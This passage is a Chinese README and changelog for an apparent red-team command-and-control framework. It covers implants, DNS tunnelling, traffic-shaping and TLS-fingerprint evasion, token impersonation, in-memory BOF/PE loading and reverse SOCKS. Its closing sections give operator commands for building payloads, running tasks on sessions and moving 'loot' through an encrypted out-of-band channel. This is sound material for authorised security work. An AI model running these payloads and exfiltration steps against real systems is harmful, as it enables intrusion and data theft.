  - `c2ctl` 动态补全与参数提示：新增 `cmd/c2ctl/completion.go`（依赖 Cobra 原生 completion 命令），`run` 位置参数动态补全 session ID（hostname/状态描述）和 capability ID（噪声级别/摘要描述）；`task get` 补全 task ID、`listener update/delete --id` 补全 listener ID；`run --param` 从 `ListCapabilities` 的 `params_schema_json` 动态生成 `key=` 候选（含 required/default/enum 描述，输入 `key=前缀` 时补全 enum 值）；新增 `c2ctl capabilities show <capability_id>` 与 `c2ctl run ... --params-help` 打印 capability 摘要与参数 schema 提示（类型/必填/默认值/枚举/描述与示例），不创建任务。
  - Web 时间线入口：顶栏新增「全局事件时间线（Outbox）」按钮打开 `components/TimelineDialog.tsx`，调用现有 `loadEvents` 刷新事件缓冲并按 `seq` 升序渲染（序号/时间/topic/aggregate/trace/payload 摘要），支持 topic/aggregate/trace/payload 文本过滤与当前过滤结果 JSON 导出（只读）。
  - 验证：新增 `internal/server/jobs_payload_test.go`（Job 注册/列表/取消/历史/上限/审计 outbox、Payload 版本→parent→diff 与 RBAC）、`implant/workhorse/bof_isolation_windows_test.go`（真实 COFF 正常/崩溃/超时）、`cmd/c2ctl/completion_test.go`（参数候选/过滤）；`internal/server`、`internal/capability`、`implant/workhorse`、`cmd/c2ctl` 目标测试与全量非 e2e 单测通过；`buf generate/lint/breaking`、Linux/Windows amd64/arm64 与 ghost/arm64 交叉构建、`cd web && npm run typecheck && npm run build`、`TestEmbeddedWebWorkbenchAssetsAndCSP` 通过。
  - 边界：Job registry 为进程内内存态（不跨重启持久化；历史仅保留最近 128 条），当前只统一纳管 PTY 与 forward/reverse Tunnel，Blob 传输与普通任务继续由各自台账管理；Async BOF 作业后续由隐蔽基线第六批以 Workhorse 内置 `linux.bof_async` 作业管理器提供，服务端 Job 注册表接入由隐蔽基线第九批补齐；PTY 取消为强制 reset/finalize。BOF 默认仍为子进程隔离（每次调用有进程启动开销，崩溃映射 `PLUGIN_CRASHED` 并保留退出码）；Windows/amd64 进程内 VEH 崩溃隔离已由隐蔽基线第六批 `linux.bof --in-process` 与 `linux.bof_pe` 守卫补齐，Linux/amd64 信号守卫由隐蔽基线第八批补齐；Linux 真机运行已由后续 e2e 覆盖。Payload 版本按 `(listener_id, name)` 自动递增，改名/换监听器会开启新系列；无下载/签名/按载荷 profile override，Web 未提供 diff UI。动态补全在未登录/服务不可达时静默降级为空候选，参数 schema 仅解析基础 JSON 属性；时间线使用前端事件缓冲（上限 500 条），不是完整历史分页/回放。
- **P0/M12 第四批：DNS 隧道、塑形 DSL 增强、TLS 指纹与报告（2026-12-31）**：
  - DNS TXT 隧道最小闭环：新增零依赖 `internal/dnstunnel` 线格式（QNAME 头 `csd/csf` + base32 35B 标签 payload，TXT 响应 10B 头 + 244B 分片，支持多查询分片、乱序重组、按 mid 缓存与超长消息分片拉取）；`internal/gateway/dns.go` 提供 `ServeDNSUDP`/`ServeDNSTCP`，逐来源 IP 令牌桶（默认 50 qps/burst 100，可配）、pending/reply 上限与 TTL、可配应答 TTL（默认 0 禁止缓存）、256 KiB 消息上限；Workhorse `implant/workhorse/dns.go` 注册 `dns` transport driver（`dns://host:port[/domain-suffix]`，`?tcp=1`/`?suffix=`），UDP 默认、TC/失败自动 TCP 回退，配置出站代理时优先 DNS-over-TCP（经统一 `dialContext`）；Teamserver 支持动态 DNS listener（`dns://host:port[/domain]`，kind `DNS`，动态绑定/释放/重启恢复/同地址协议切换）与可选 bootstrap `--implant-dns-addr` + `--implant-dns-ttl/--implant-dns-qps/--implant-dns-burst`；`c2ctl listener create/update --protocol dns`；Web 协议选择器/端点迁移加入 DNS。DNS 仍完全经过既有 RoE CIDR、Noise_IK、任务策略/审批/租约/审计边界。
  - Shaping DSL 增强：`internal/shaping` 增量支持 `upstream/downstream.transforms` 可逆管线（`gzip`、`xor`、`xchacha20`（XChaCha20-Poly1305，随机 24B nonce 前置））、编码 `base64_std`/`hex`、`placement` (`json`/`form`/`template`/`raw`) 与 `{{payload}}`/`{{ts}}`/`{{chaff}}`/`{{extra:NAME}}` 模板；`Parse/Normalize` 严格校验；新增 `LintProfile`/`DiffProfiles`/`DryRunProfile`；CLI `c2ctl profile lint --file` 与 `profile dry-run --file [--compare other.json] [--sample text] [--json]`。旧 profile 默认行为保持兼容（placement 默认 json、无 transforms 等价旧逻辑）。
  - TLS 指纹配置：`internal/provision/tlsfingerprint.go` 新增 `TLSFingerprintConfig`（`alpn`/`min_version`/`max_version`/`cipher_suites`/`curves`/`server_name`/`disable_session_tickets`/`disable_http2`，严格 JSON 拒绝未知字段），应用到 HTTP/DoH/Edge（`http.Transport.TLSClientConfig`、`ForceAttemptHTTP2`）与 WebSocket（`wsDialWithDialer` 共享 TLS 配置）；`c2ctl build --tls-fingerprint file.json` / `implant enroll --tls-fingerprint` 嵌入；构建谱系仅记录布尔 `tls_fingerprint`。
  - 报告与 Web 入口：`internal/report` 增加 advisory ATT&CK 基础映射（针对内置能力，不参与策略/执行决策）、`Snapshot.Attack` 与 `summary.attack_techniques`、Markdown ATT&CK 表、自包含可打印 `HTML()`（`html/template` 转义、零脚本、打印样式）与 ATT&CK Navigator layer JSON；CLI `c2ctl report --format md|json|html|navigator`；新增 Web `GET /api/web/report?format=html|md|json|navigator&vrf=&tasks_limit=&events_limit=`（operator API auth，auditor GET 可读；HTML 带独立 CSP 与下载头），顶栏新增报告导出按钮（按当前 VRF 过滤下载 HTML）。
  - 跨平台：验证 Linux/Windows amd64 与 arm64 的 `workhorse`/`teamserver`/`c2ctl` 交叉构建（含 Windows/Linux `workhorse -tags ghost`）与 Linux `tests/e2e` 编译。
  - 验证：`go test ./internal/dnstunnel ./internal/gateway ./internal/shaping ./internal/provision ./internal/report ./internal/server ./implant/workhorse` 与全量非 e2e 单测通过；真实 Teamserver 动态 DNS listener + `c2ctl build` 生成 Workhorse 的 Windows 实机闭环验证：DNS 隧道上线 `ONLINE`（UDP 多查询分片/应答拉取），并经隧道提交 `linux.whoami` 返回 `COMMITTED` 与结果。
  - 边界：DNS 仅实现 TXT 编码最小闭环（无源端口 53 特权、无递归解析器权威部署/DDNS/域名前置，默认需显式端口；不携带 DoH）；shaping placement 当时仅 body 级（header/cookie/query 放置、随机路由与响应头/Set-Cookie 解析已由传输隐蔽第一批补齐）；`xchacha20`/`xor` 密钥保存在 profile 内仅为外层可逆变换而非替代 Noise/TLS，未引入 uTLS/GREASE/ClientHello 扩展重排/ECH，HTTPS 代理自身 TLS 未应用指纹配置；报告 ATT&CK 映射为静态内置表（自定义/模块能力不自动推断），HTML 通过浏览器打印生成 PDF（无服务端 PDF 引擎），未新增报告持久化表；无新增依赖，无需变更 `deps.lock`。
- **P0/M12 第三批：传输驱动抽象、出站代理链、模块仓库/BOF-PE 底座（2026-12-30）**：
  - 传输驱动与出站代理：`implant/workhorse/transport.go` 把 HTTP/WS/TCP/DoH/边缘/信标载体选择收口为 `transportDriver` 注册表；`internal/provision` 新增可选 `proxy_url`（`http`/`https` CONNECT 或 `socks5`/`socks5h`，支持 URL userinfo 认证，不写入构建 spec/日志），Workhorse `proxy.go` 统一出口 dialer 并接入 HTTP/DoH/Edge、WS、TCP 全部载体；`c2ctl build --proxy` 与 `c2ctl implant enroll --proxy` 可嵌入配置（内存配置用后清零凭据）。
  - 模块仓库与插件 ABI：迁移 0025 新增 `module_packages` 表（二进制存内容寻址 Blob，按 `artifact_sha256` 关联）；`plugin.proto` 增量 `ModulePackage` 消息、`PLUGIN_UNIT_KIND_BOF_PE` 与 `PluginInvocation`（`job_id`/`zeroize_on_exit`/`deadline_unix_ms`）；新增 `internal/module`（严格 manifest、版本/入口/依赖/DLL 导入校验，artifact+manifest 联合 Ed25519 签名）与 `internal/plugin`（调用/结构化输出契约、边界校验与 `PluginOutcome` 转换）；`ListModulePackages`/`UpsertModulePackage`/`DeleteModulePackage` RPC（Connect-JSON、项目范围隔离、admin 写/auditor 读、`module.package.*` 审计与 outbox）；`c2ctl module sign/verify/publish(install)/list/delete(remove)`。
  - BOF-PE 原型与 DLL 导入治理：`internal/bofpe` 实现 Windows amd64 PE32+ DLL 内存加载（DIR64 重定位、导入表解析、按页 W^X 保护、拒绝 RWX/转发导出、16 MiB 上限），新增 `linux.bof_pe`（`EXEC_UNIT_BOF_PE`，human-only、L3、`ai_allowed=false`、声明 `ExtraDLLImports`）；`ExtraDLLImports` 透传至策略上下文/证据，默认策略新增 `opsec.dll_imports.review`（priority 36，未包裹包络时要求人工审批）；修复 `BeaconUseToken(0)` 兼容性并补充 Beacon API 测试。
  - 验证：`go test ./internal/bofpe ./internal/module ./internal/plugin ./internal/provision ./internal/server ./internal/task ./internal/policy ./internal/capability ./internal/beacon ./implant/workhorse`、`buf lint`/`buf breaking`、`go vet`、Linux/Windows/ghost/arm64 交叉构建与 `cd web && npm run typecheck && npm run build` 全部通过。
  - 边界：仅 Workhorse 客户端驱动抽象，服务端 `ListenerDriver` 与 TLS 指纹/ClientHello 控制未重构；模块仓库当前不做包归档/下载与离线安装（模块任务派发与 Web 管理页已由隐蔽基线第五批补齐：`DispatchModulePackage` + Governance「模块仓库」tab）；`internal/plugin` 目前是契约与边界助手，Workhorse 仍按能力 ID 分发；BOF-PE 仅支持无 TLS 回调/无转发导出的 PE32+ DLL；Windows/amd64 的 VEH 进程内崩溃隔离（BOF-PE 与 COFF `in_process`）已由隐蔽基线第六批补齐，Linux/amd64 COFF `in_process` 信号守卫由隐蔽基线第八批补齐；出站代理仅单跳无代理链/代理池。
- **P0/M12 第二批：后渗透能力包 v3-1（2026-12-30）**：
  - 新增 8 个内置能力（总数 33→41）：`linux.process_control`（kill/force_kill/suspend/resume，Linux signal / Windows TerminateProcess + NtSuspend/NtResumeProcess）、`linux.service_enum`（Windows SCM `EnumServicesStatusEx` 只读枚举 / Linux systemd+init 文件枚举）、`linux.registry_write` 与 cleanup 配方 `linux.registry_delete`（HKCU/HKLM 字符串/expand_string/dword/qword、写入后回读核验、幂等删除与 absent 校验）、`linux.port_scan`（有界 CIDR/单 IP + 端口列表/范围，最多 64 主机/64 端口，IPv4 /16+、IPv6 /112+ 前缀护栏，并发/单次超时与 `cidr` 目标锁）、`linux.screenshot`（Windows GDI `CreateDIBSection`+BitBlt 截图、缩放并以 PNG base64 返回，Linux `supported:false`）、`linux.clipboard`（Windows CF_UNICODETEXT get/set，64KiB 上限，Linux `supported:false`）、`linux.token_impersonate`（Windows 打开目标进程令牌→DuplicateTokenEx→锁定 OS 线程 SetThreadToken→读取线程令牌账户/SID/提权/特权→立即恢复并返回 `reverted`，Linux `supported:false`；持久化跨任务模拟仍需专用工作线程设计）。
  - 治理：全部登记完整 manifest 并经 capability linter；7 个攻防能力 `noise_tier=3`、`AT_MOST_ONCE`、`ai_allowed=false`、`EXCLUSIVE_MUTATE`、`requires_clean_state` + EDRMatrix（MCP/AI 自动隐藏/硬拒），默认策略人工提交进入 `PENDING_APPROVAL`（`opsec.noise.high_hitl`）、AI 硬拒 `opsec.ai.not_allowed`；`service_enum` 为 L1 共享读 AI 允许；`registry_write` 为 `MutatesState` + `FootprintKind=REGISTRY` 绑定 `linux.registry_delete` 清理 recipe（参数模板 hive/path/name），`registry_delete` 为 `CLEANUP`；`process_control`/`token_impersonate` 带 pid 目标锁，`port_scan` 带 cidr 目标锁。
  - 世界模型投影：`linux.port_scan` 开放端口生成 ENDPOINT（`endpoint_port`）及 `CAN_REACH`/`EXPOSES` 边与观测；`linux.service_enum` 对 Defender/CrowdStrike 等服务名生成 SECURITY_CONTROL；`linux.registry_write` 生成 ARTIFACT `persistence_item` + `EVIDENCED_BY` + 脱敏观测；`linux.token_impersonate` 按 Windows SID 生成 IDENTITY + `CONTROLS` + 观测；`screenshot`/`clipboard` 不在世界模型保存原始内容（仅 TaintOutput 结果）。
  - 测试：`internal/capability/capscan_test.go`（端口/目标展开与越界拒绝）、`internal/task/caps_v3_governance_test.go`（人工 HITL/AI 硬拒、service_enum 低噪直通、registry_write→footprint→registry_delete→VERIFIED_CLEANED 闭环）、`internal/worldmodel/capability_projection_v3_test.go`、`implant/workhorse/caps_v3_test.go`（真机端口扫描、真实进程 suspend/resume/force_kill、服务枚举、注册表写入/回读/两阶段删除、剪贴板往返、真实 GDI 截图 PNG 校验、自身令牌 one-shot 模拟与自动恢复）。
  - 边界：Windows-only 能力在 Linux 上返回 `supported:false`；`token_impersonate` 为 one-shot（返回前自动 revert）且需目标进程令牌权限，未提供跨任务的持久化线程模拟；`screenshot`/`clipboard` 需交互桌面/剪贴板访问，无持久化副作用；`registry_write` 要求有效清理配方审批流，删除值后不递归删除空键；`port_scan` 仅 TCP connect 扫描、无 UDP/服务识别/结果持久化。
- **P0/M12 第一批：Windows ConPTY 与端口转发/反向 SOCKS（2026-12-30）**：
  - Windows ConPTY 玻璃柜终端：`implant/workhorse/pty_windows.go` 通过
    `CreatePseudoConsole` / `ResizePseudoConsole` / `ClosePseudoConsole` 与
    `PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE` 启动 `cmd.exe`（或指定
    `powershell.exe` 等），复用既有 `PivotOpen.protocol="pty"`、xterm
    `TerminalTab`、Asciicast 录像与 `pty.open`/`pty.close` 审计；显式清空
    `STARTF_USESTDHANDLES` 防止 Workhorse 自身被重定向的 stdio 覆盖 ConPTY
    通道，`/bin/sh` 默认值在 Windows 上回退到 `COMSPEC`；`pty_other.go` 仅保留
    非 Linux/Windows 的明确不支持返回，`linux.pty` 契约 `OS` 扩为
    `linux`/`windows`（仍为 human-only、高噪声、不可由 MCP/AI 触发）。
  - 端口转发/反向转发/反向 SOCKS：`wire.proto` 增量
    `PivotOpenResult.peer/parent_stream_id`；Workhorse `protocol="reverse"`
    在目标侧 `net.Listen` 并接受连接，使用偶数流 ID 作为 implant 发起流，
    复用 L3 Pivot credit-window 流控；`internal/pivot.Manager.OpenReverse` /
    `ReverseListener` 管理控制流与接受到的流；`ControlService.Tunnel` 增量
    `TunnelOpen.reverse/bind_host/bind_port`、`TunnelData/TunnelClose.stream_id`、
    `TunnelOpenResult.accepted/stream_id/peer`，支持在单条 bidi RPC 上多路复用
    多个被接受连接到操作员侧（`internal/server/tunnel_reverse.go`），并在
    Tunnel 入口增加 `requireSessionAccess` 项目范围校验。
  - CLI：`c2ctl portfwd` 支持本地转发（`--listen`/`--target`）、远程/反向转发
    （`--reverse --bind --local`）与反向 SOCKS5（`--reverse --bind --socks`，
    操作员侧 SOCKS5 握手后经同一会话的 forward Tunnel 连接目标）；`c2ctl socks`
    保持本地 SOCKS5 并复用共享 Tunnel/桥接助手；Web 基建「流量与数据面」提示
    反向监听流也会出现在 L3 流控表中。
  - 测试与验证：`internal/pivot/reverse_test.go`（反向监听/偶数流/credit/close/
    关闭后不再接受）、`internal/server/tunnel_reverse_test.go`（真实
    `ControlServer.Tunnel` reverse 多路复用闭环）、`implant/workhorse` 的
    `TestOpenPTYConnWindowsConPTY`（本机真实 ConPTY 输出/Resize/非法尺寸）与
    `TestImplantReverseListenerAcceptsAndRelays`（真实目标侧监听与双向数据）。
  - 边界：Windows ConPTY 需 Windows 10 1809+；当前转发规则随 CLI 进程存活，
    不做持久化（进程退出即撤销）；反向监听绑定在植入体网络侧，不计入
    `listeners` 表，也无独立 capability/策略门禁（仍要求已认证操作员且通过
    项目范围校验）；暂不提供 Windows arm64 转发/终端（并入后续跨平台批次）。
- **客户端 SDK 与终端 TUI（2026-12-30）**：
  - Go SDK `pkg/sdk`：`NewClient`/`NewClientFromCredentials` 支持 token（admin
    gRPC 明文）与短效 mTLS 角色证书两种鉴权及 `--` 凭据文件加载/保存
    （`$CYBERSTRIKE_CREDENTIALS`/XDG 同 `c2ctl`），`WithAuth` 统一附加 Bearer；
    封装 `ServerInfo/ListSessions/ListTasks/GetTask/ListCapabilities/ListApprovals/
    DecideApproval/CreateTask/CancelTask/CancelSessionTasks/ListEvents/GetArtifact/
    GetTrace`；`CreateTaskInput` 自动补全幂等/追踪 ID 与默认 `{}` 参数；
    `WaitTask/RunTask` 轮询终态（`WaitOptions{FailOnNonCommitted}` 返回
    `*TaskError`）；`WatchEvents` 支持断线指数退避重连、按最后 `seq` 续流、
    重复过滤、`OnStatus` 连接状态和处理器错误立即停止；`Control()` 暴露全部
    原始 RPC。
  - Python SDK `sdk/python`（零第三方依赖，仅标准库）：连接 Teamserver Web
    Connect-JSON（`POST /cyberstrike.v1.ControlService/<Method>`）与 SSE
    `/api/web/events/stream`；`Client.login`/`Credentials.load/save`（独立
    `$CYBERSTRIKE_PYTHON_CREDENTIALS` 或 XDG 路径，支持 HTTPS/net mTLS 证书）、
    响应 camelCase→snake_case 归一化、`TaskRequest`/`create_task` 自动 base64
    `params_json`、`wait_task/run_task(raise_on_error)`、审批/会话/任务/能力/
    事件/产物（`data` 解码为 bytes）封装、`watch_events()` 生成器（网络/5xx
    从最后 `seq` 重连，401/403 直接抛 `CyberStrikeError`）与
    `python -m cyberstrike login|sessions|events` 小工具；`sdk/python/examples/
    event_hook.py` 展示 `session.online` 钩子。测试 `sdk/python/tests/test_client.py`。
  - 终端 TUI `c2ctl tui`（`internal/tui` 手写 ANSI，无 Bubble Tea/新依赖）：
    全屏备用屏+隐藏光标+raw 模式（复用 `platformMakeRaw/Size/ResizeEvents`）；
    顶栏显示版本/服务器/操作员/在线会话/任务/待审批/事件数/SSE 连接状态/刷新
    时间；左侧会话表（host/user/state/sleep，按过滤与视口滚动）；右侧 4 个页签
    `1 Tasks / 2 Events / 3 Approvals / 4 Help`；`Tab` 切换焦点、`↑↓/jk/PgUp/PgDn`
    选择、`e`/`!` 打开能力运行提示（`capability_id [json]`，`Tab` 基于
    `ListCapabilities` 补全；`!` 显式 --force，RoE 硬拒绝仍由服务端拒绝）、`c`
    二次确认级联取消会话任务、`a`/`d` 审批通过/填写理由驳回、`v/Enter` 任务/事件/
    审批详情覆盖层（结果按已知 protobuf 类型格式化）、`/` 过滤会话、`r` 刷新、
    `Esc` 关闭详情/清除过滤/取消提示、`q`/`Ctrl+C` 退出；SSE 事件流自动重连、
    500 条环形缓冲、事件驱动刷新（去抖合并）与 2s 周期刷新；`--snapshot` 输出
    单帧无交互视图（适合非 TTY/自动化），`--no-color`/`--refresh`/`--width`/
    `--height` 可调；`cmd/c2ctl` 通过 `sdkTUIBackend` 适配 `pkg/sdk`。
  - 未改动 proto/数据库迁移/Web/npm 依赖；`go test ./pkg/sdk ./internal/tui -count=1`
    与 `PYTHONPATH=sdk/python python -m unittest discover -s sdk/python/tests -v`
    覆盖鉴权、凭据、任务等待、事件重连/顺序、TUI 渲染/键盘解析/命令生成/清理。

## 目录

```
proto/cyberstrike/v1/   五份契约与共享消息
gen/go/                 生成的 Go 代码
schema/                 capability manifest JSON Schema
internal/store/         嵌入式 SQLite 迁移、单写协程、Outbox、审计
internal/wire/          L3 帧确定性编解码与校验
internal/worldmodel/    世界模型 v1：观测、归并、规范节点/边、图投影
internal/task/          任务状态机 v1、派发、结果归一化、footprint 生命周期
internal/gateway/       植入体 HTTP/WebSocket/TCP/DoH/DNS-TXT/Noise_IK 网关（/v1/{handshake,poll,ws,doh}、/dns-query、UDP/TCP DNS 隧道、/oob/、塑形路由）
internal/bytecode/      BYTECODE_VM 轨道：CSVM v1 紧凑格式、受限 DSL 编译器/lint/反汇编、纯数据解释器
internal/dohwire/        RFC 8484 DNS 线格式编解码（TXT cs.doh + EDNS0 选项 65001 分片）
internal/dnstunnel/      DNS TXT 隧道线格式（QNAME 头/base32 标签、TXT 分片响应、消息分片）
internal/pivot/         服务端 L3 Pivot/SOCKS/RELAY 流管理、信用窗口流控
internal/oob/           OOB 加密分片数据面（XChaCha20-Poly1305、Hub/客户端、可选 S3 兼容外部对象存储后端）
internal/transfer/      分片 SACK 位图、缺失范围与编码
internal/envelope/      Argon2id 密钥信封、DEK 管理与数据密封
internal/memlock/       mlock 锁页内存（KEK/DEK，免 GC/免 swap/core）
internal/pki/           控制面/边缘分域 CA、角色证书、冷端 Ed25519 签名
internal/shaping/       结构化 L1 流量 Profile（可逆 transforms、json/form/template/raw/header/cookie/query 放置、随机路由、响应头/Set-Cookie 解析、模板、Lint/Diff/DryRun）、时间窗 HMAC 令牌
internal/edge/          边缘准入、JA3、防重放、诱饵、回源流与 WebSocket
internal/policy/        CEL 五阶段策略引擎、默认规则包、回归与替代推荐
internal/server/        Teamserver 启动、gRPC 控制面、鉴权与令牌、Outbox Webhook 订阅与投递 worker
internal/noisechan/     Noise_IK 配置与显式 nonce 封装
internal/blob/          内容寻址 Blob 存储
internal/blobxfer/      M8-3 流式 Blob 传输（带内 SACK 位图 + OOB 自动交接、暂存文件、checkpoint、去重提交）
internal/capability/    M1/M4 能力注册表、清单解析与三条硬门禁
internal/provision/     植入体配置格式（c2ctl 写、植入体读；HTTP/WS/TCP/DoH/DNS/pipe 端点、出站代理、TLS 指纹、beacon_shaping、重协商与静态公钥字段）
internal/playbook/      确定性 Playbook DAG/控制流（条件分支、延迟、成功/失败边）、持久化自定义 Playbook/运行账本与参数模板（RPC/CLI/Web/MCP 经任务引擎执行）
internal/backup/        Teamserver 数据目录一致性备份/校验/恢复（SQLite VACUUM INTO、密钥/PKI/Blob、摘要清单）
internal/soak/          200 会话/5000 任务规模与 outbox 排空的内置压测基线
internal/hbpolicy/      心跳与工作窗口共享模型（窗口语法、Effective 覆盖、ActiveElapsed）
internal/serverkey/     M9 服务端静态公钥轮换规范化消息与冷端 Ed25519 验签
internal/buildfactory/  M5 BuildSpec、变异装配、静态预检、沙箱验证与血缘
internal/sandbox/       unshare/prlimit 受限进程执行与诊断
internal/analyzer/      M5 离线解析路由、解析器、worker 协调与幂等状态
internal/report/        Markdown/JSON/HTML/Navigator 评估报告渲染与 advisory ATT&CK 映射
internal/redact/        M6 可逆语义脱敏映射、Schema 还原与随机边界污点围栏
internal/roles/         M6 五类 AI Agent 角色常量与解析
internal/board/         M6 确定性世界模型投影与不可信文本拆分
internal/mcp/           M6 原生 MCP 服务（stdio/HTTP+SSE、工具/资源/通知/票据、Playbook 提议、静态工具目录）
internal/ai/            M6 编排运行时（检查点、调度、意图编译、模型路由、轨迹）
internal/harden/        进程硬化（Linux RLIMIT_CORE=0）
internal/runbook/       M7 五级失陷处置 Runbook 定义
cmd/{teamserver,c2ctl,agentd,builder,analyzer,analyzer-worker,soak}
                        Teamserver / CLI / AI 运行时与 MCP / 构建工厂 / 解析协调器与 worker / 规模基线
implant/workhorse-rs/   Rust Workhorse 植入体（唯一实现：传输/能力/PTY/Pivot/BOF/VM/Ghost 等）
implant/ghost/{common,stage0,stage1}/
                        Ghost 原生链：共享包/ABI 头、C Stage-0 加载器、无导入 Stage-1
internal/ghostbuild/    Ghost 原生链打包器（--ghost-native，Stage-1/核心加密与 PE 附加包）
pkg/sdk/                Go 控制面 SDK（token/mTLS 凭据、任务等待、WatchEvents 重连、原始 Control 入口）
sdk/python/             零依赖 Python SDK（Connect-JSON + SSE、任务/审批/产物封装、事件钩子示例与测试）
internal/tui/           终端 TUI 状态机/渲染/键盘解析/事件循环（c2ctl tui 使用，可无 TTY 快照）
implant/abi/            插件 ABI 契约说明
edge/gateway/           无状态边缘前置二进制（L1 准入/诱饵/mTLS 回源）
profiles/               结构化 L1 塑形 Profile 示例
scripts/wine-local.sh   本地用户态 Wine 启动器（Wine 不随仓库分发）
scripts/build-ghost-stage0.sh  mingw-w64 构建原生 Ghost Stage-0 加载器
scripts/supply-chain-check.sh  依赖锁哈希/零出网/密钥卫生校验
deps.lock               go.mod / go.sum 的 SHA-256 依赖锁清单
tests/e2e/              端到端测试（Linux/Windows/M3/M4/M5/M6/M7/M8/M9/M10）
web/                    Vite+React+TS+Tailwind 工作台源码（web/src）、入库构建产物 web/dist 与生成 TS 契约
policies/               示例策略包（YAML，CEL 表达式）
capabilities/           示例能力清单（YAML）
buildspecs/             示例 M5 构建配方（YAML）
models/                 示例 M6 分层模型路由配置（YAML）
lab/ agent/             后续/可选组件占位
Docs/                   设计文档与实施计划
adr/                    架构决策记录
```

## 开发命令

依赖：Go 1.26+、buf 1.76+、Node 24+。

```bash
make proto       # buf generate（Go + TS）
make lint        # buf lint
make test        # go test ./...
make web-build   # cd web && npm run build（Vite 产物写入 web/dist 并内嵌）
make build       # web-build + go build ./...
make typecheck   # web 下 tsc --noEmit
make check       # lint + test + build + typecheck
make e2e         # 真实二进制端到端测试（Linux/Windows/M3/M4/M5/M6/M7/M8/M9/M10）
```

首次使用前安装生成器：

```bash
go install github.com/bufbuild/buf/cmd/buf@v1.76.0
go install google.golang.org/protobuf/cmd/protoc-gen-go@v1.36.12
```

`make breaking` 针对 Git 基线分支（默认 `main`）检查 Proto 兼容性。

## M1 手动验收

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
cargo build --release --manifest-path implant/workhorse-rs/Cargo.toml --locked

./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# scope 必须覆盖 CheckinReport 里的全部 IPv4 地址（多网卡主机重复传 --scope）
# 也可用 --protocol ws/tcp/doh+http 等并只写 host:port（Web 新建监听器有协议下拉）
./bin/c2ctl listener create --name lab --url http://127.0.0.1:8080 \
  --vrf vrf-lab --scope 127.0.0.0/8
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json
./implant/workhorse-rs/target/release/workhorse -config implant.json &

./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait
./bin/c2ctl run <session_id> linux.cat --param path=/etc/hostname --wait
./bin/c2ctl trace <trace_id>
./bin/c2ctl events --follow
```

自动化版本见 `tests/e2e`；端到端测试在临时目录中启动 Teamserver、植入体和
`c2ctl`，不需要预先占用端口或写入 `~/.config`。

## M2 快速验证

```bash
# 在 M1 手动步骤的 listener/session 就绪后：
./bin/c2ctl build --listener <listener_id> --out payload.bin --source .
./payload.bin &                       # 内嵌配置，无需 -config

./bin/c2ctl socks --session <session_id> --listen 127.0.0.1:1080

./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo.txt --param data_base64=aGVsbG8= --wait
./bin/c2ctl cleanup plan
./bin/c2ctl cleanup run --session <session_id>

./bin/c2ctl download <session_id> /path/to/large-file --out local.bin --chunk-size 65536
./bin/c2ctl upload <session_id> ./local.bin /tmp/remote.bin --chunk-size 65536

# P2P：原始 TCP 转发到 listener，或 L3 RELAY 隔离中继（子载荷直接连父节点）
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param listen=127.0.0.1:18080 --param target=127.0.0.1:8080 --wait
./bin/c2ctl build --listener <listener_id> --out child.bin --source . \
  --server-url http://127.0.0.1:18080
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param listen=127.0.0.1:18081 --param transport=relay --wait
./bin/c2ctl build --listener <listener_id> --out relay-child.bin --source . \
  --server-url http://127.0.0.1:18081
# Windows 会话：SMB Named Pipe 父/子（child 用 --server-url pipe://cs-demo）
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param 'listen=\\.\pipe\cs-demo' --param transport=smb --wait

# OOB 加密分片旁路（Hub 仅见密文，get 后远端 burn）
./bin/c2ctl oob serve --listen 127.0.0.1:9000 --admin-token change-me &
./bin/c2ctl oob offer --hub http://127.0.0.1:9000 --admin-token change-me \
  --chunk-count 4 --base-url http://127.0.0.1:9000 --out offer.json --key-out offer.key
./bin/c2ctl oob put --offer offer.json --key offer.key --file ./loot.bin
./bin/c2ctl oob get --offer offer.json --key offer.key --out ./restored.bin

./bin/c2ctl run <session_id> linux.bof \
  --param path=tests/e2e/testdata/bof_demo.o --wait
./bin/c2ctl bof <session_id> tests/e2e/testdata/bof_beacon_demo.o \
  --arg z:world --arg i:42          # Windows 会话：Beacon API + KERNEL32$ 导入
./bin/c2ctl implant revoke <implant_uuid>
```

`python3` 或自带的 SOCKS5 客户端可通过 `socks` 监听访问目标可达网络。
端到端自动化见 `tests/e2e`（`make e2e`）。

## M3 边缘前置与信封加密快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/edge ./edge/gateway

# 1. 口令文件启用信封加密（Argon2id → KEK → db/blob/vault DEK）
head -c 32 /dev/urandom | base64 > ./passphrase && chmod 600 ./passphrase
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --passphrase-file ./passphrase --edge-addr 127.0.0.1:7444 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 2. 建 Listener（自动生成 per-listener L1 边缘密钥）并发布塑形 Profile
./bin/c2ctl listener create --name edge-lab --url http://127.0.0.1:8080 \
  --vrf vrf-edge --scope 127.0.0.0/8
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 1 --file profiles/example-saas-telemetry.json

# 3. 注册并启动两个边缘节点（mTLS 回源自动建立并拉取 Profile）
./bin/c2ctl edge create --name edge-a --listen 127.0.0.1:9443 --out edge-a.json
./bin/edge --config edge-a.json &
./bin/c2ctl edge create --name edge-b --listen 127.0.0.1:9444 --out edge-b.json
./bin/edge --config edge-b.json &

# 4. 构建经主/备边缘上线的载荷（L1 只看到 L2 密文）
./bin/c2ctl build --listener <listener_id> --out edge-payload --source . \
  --edge-url https://127.0.0.1:9443 --edge-url https://127.0.0.1:9444
./edge-payload &
./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait

# 5. 热发布 v2（v1 保持共存）、计划迁移、吊销、PKI 与密钥焚毁
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 2 --file profiles/example-saas-telemetry.json
./bin/c2ctl listener endpoints <listener_id> \
  --url https://127.0.0.1:9444 --url https://127.0.0.1:9443
./bin/c2ctl edge list
./bin/c2ctl edge revoke <edge_id>
